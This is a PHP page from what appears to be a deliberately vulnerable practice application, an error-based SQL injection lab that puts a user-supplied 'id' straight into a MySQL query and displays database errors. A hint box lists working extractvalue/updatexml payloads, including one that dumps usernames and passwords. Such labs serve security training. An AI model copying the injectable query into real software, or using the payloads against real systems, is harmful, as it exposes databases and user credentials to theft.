<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQLi Error Based';
include '../includes/header.php';
$result=[]; $query=''; $error='';
if(isset($_GET['id'])){
    $id=$_GET['id'];
    $query="SELECT id,name,description FROM blog WHERE id=$id";
    $res=mysqli_query($conn,$query);
    if($res){ while($r=mysqli_fetch_assoc($res)) $result[]=$r; } else $error=mysqli_error($conn);
    siem_log($conn,'WARN','SQLI_ERROR',"Error-based SQLi: id=$id",$query);
}
?>
<div class="container">
<div class="page-title">💉 SQL Injection — Error Based</div>
<div class="page-desc">ID: sqli-06 | CRITICAL — Extract data through MySQL error messages</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📝 Blog Post Lookup</div>
  <form method="GET">
    <div class="form-group"><label>Post ID</label><input type="text" name="id" value="<?php echo htmlspecialchars($_GET['id']??'1'); ?>"></div>
    <button type="submit" class="btn btn-danger">Get Post</button>
  </form>
  <?php if($query): ?><div class="terminal" style="margin-top:10px;"><span style="color:#f85149;">SQL:</span> <?php echo htmlspecialchars($query); ?><?php if($error): ?><br><span style="color:#f85149;">MySQL Error: <?php echo htmlspecialchars($error); ?></span><?php endif; ?></div><?php endif; ?>
  <?php foreach($result as $r): ?><div class="card" style="margin-top:10px;"><b><?php echo htmlspecialchars($r['name']??''); ?></b><p style="font-size:12px;color:var(--text2);margin-top:6px;"><?php echo htmlspecialchars($r['description']??''); ?></p></div><?php endforeach; ?>
</div>
<div class="card">
  <div class="card-title">💡 Error-Based Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
  <code>1 AND extractvalue(1,concat(0x7e,(SELECT version())))-- -</code><br>
  <code>1 AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -</code><br>
  <code>1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,0x3a,password) FROM users)))-- -</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
